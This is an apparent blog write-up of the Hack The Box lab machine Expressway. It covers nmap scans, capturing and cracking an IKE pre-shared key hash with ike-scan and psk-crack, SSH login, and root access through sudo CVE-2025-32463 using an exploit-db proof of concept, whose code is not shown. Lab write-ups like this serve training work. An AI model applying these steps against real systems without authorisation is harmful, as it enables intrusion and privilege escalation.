---
title: "HTB Expressway: Linux Machine Writeup"
date: 2025-09-20 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, cve-2025-32463, sudo, ike, tftp, ssh, nmap]
description: "HTB Expressway Linux machine walkthrough: enumeration, IKE hash cracking, SSH access, and sudo CVE-2025-32463 privilege escalation to root."
image:
  path: /assets/img/posts/htb-expressway/cover.png
  alt: HTB Expressway cover image
---

> Machine: [Expressway](https://app.hackthebox.com/machines/Expressway) (HTB Linux)  
> Notion: [Expressway (HTB Linux)](https://app.notion.com/p/274ce541ac89809783cfcde2c3591a7e)

## Difficulty: Easy

## Enumeration

### Nmap

```text
┌──(kali㉿kali)-[~]
└─$ nmap -sVC -Pn 10.10.11.87 -T4
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-20 19:53 EDT
Nmap scan report for 10.10.11.87
Host is up (0.63s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 8 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 58.23 seconds
```

```text
┌──(kali㉿kali)-[~]
└─$ nmap -sVC -Pn 10.10.11.87 -T4 -p-
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-20 19:55 EDT
Stats: 0:02:30 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 19.85% done, ETC: 20:08 (10:06 remaining)
Nmap scan report for 10.10.11.87
Host is up (1.2s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 8 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 3080.18 seconds
```

Enumeration on TCP port only showing

**SSH on port 22** which version is OpenSSH 10.0p2 which up-to-date.

So Moved to Basic Nmap scan on UDP ports.

### Nmap UDP scan

```text
──(kali㉿kali)-[~]
└─$ nmap -sVC 10.10.11.87 -T4 -sU
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-20 19:55 EDT
Warning: 10.10.11.87 giving up on port because retransmission cap hit (6).
Stats: 0:01:00 elapsed, 0 hosts completed (1 up), 1 undergoing UDP Scan
Stats: 0:08:40 elapsed, 0 hosts completed (1 up), 1 undergoing UDP Scan
UDP Scan Timing: About 46.71% done, ETC: 20:14 (09:53 remaining)
Nmap scan report for 10.10.11.87
Host is up (1.1s latency).
Not shown: 993 closed udp ports (port-unreach)
PORT      STATE         SERVICE     VERSION
68/udp    open|filtered dhcpc
69/udp    open          tftp        Netkit tftpd or atftpd
500/udp   open          isakmp?
| ike-version:
|  attributes:
|    XAUTH
|_   Dead Peer Detection v1.0
| fingerprint-strings:
|   IKE_MAIN_MODE:
|_   "3DUfwo...
959/udp   open|filtered unknown
1068/udp  open|filtered instl_bootc
4500/udp  open|filtered nat-t-ike
17424/udp open|filtered unknown
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service : ...
```

**UDP port 500 is the designated network port for the Internet Key Exchange (IKE) protocol**, which is the foundational component for establishing IPsec VPNs (Virtual Private Networks). Think of it as the "front door" where two devices start the conversation to build a secure, encrypted tunnel between them.

While searching on internet more about this port 500 found this blog.

[IPsec/IKE VPN - Port 500/UDP \| VeryLazyTech](https://www.verylazytech.com/network-pentesting/ipsec-ike-vpn-port-500-udp)

### Extract VPN Group Name & Hash

If aggressive mode is enabled, use `ike-scan` to grab the pre-shared key (PSK) hash.

```text
ike-scan -A --pskcrack <target_ip>
```

If a PSK hash is found, crack it using `pskcrack`:

```text
pskcrack hashfile.txt
```

### Hash Crack

```text
┌──(kali㉿kali)-[~/htb/expressway]
└─$ psk-crack hash.txt -d /usr/share/wordlists/rockyou.txt
Starting psk-crack [ike-scan 1.9.6] (http://www.nta-monitor.com/tools/ike-scan/)
Running in dictionary cracking mode
key "<REDACTED>" matches SHA1 hash 71d7176be007f0fe454591fae0f15bed59c2bacf
Ending psk-crack: 8045040 iterations in 14.040 seconds (573025.69 iterations/sec)
```

### SSH Connection

```text
┌──(kali㉿kali)-[~/htb/expressway]
└─$ ssh ike@10.10.11.87
ike@10.10.11.87's password:
Last login: Sat Sep 20 22:08:23 BST 2025 from 10.10.16.86 on ssh
Linux expressway.htb 6.16.7+deb14-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.16.7-1 (2025-09-11) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in
/usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
ike@expressway:~$
```

## Privilege Escalation

```text
ike@expressway:/tmp$ sudo -V
Sudo version 1.9.17
Sudoers policy plugin version 1.9.17
Sudoers file grammar version 50
Sudoers I/O plugin version 1.9.17
Sudoers audit plugin version 1.9.17
```

Found out that **sudo version is 1.9.17 and it is vulnerable to CVE-2025-32463**.

[Sudo chroot 1.9.17 - Local Privilege Escalation](https://www.exploit-db.com/exploits/52352)

Using a PoC will get us a root user if exploit works without any issues.

Copy and paste the payload and run it.

```text
ike@expressway:/tmp$ ./w.sh
woot!
root@expressway:/# id
uid=0(root) gid=0(root) groups=0(root),13(proxy),1001(ike)
```
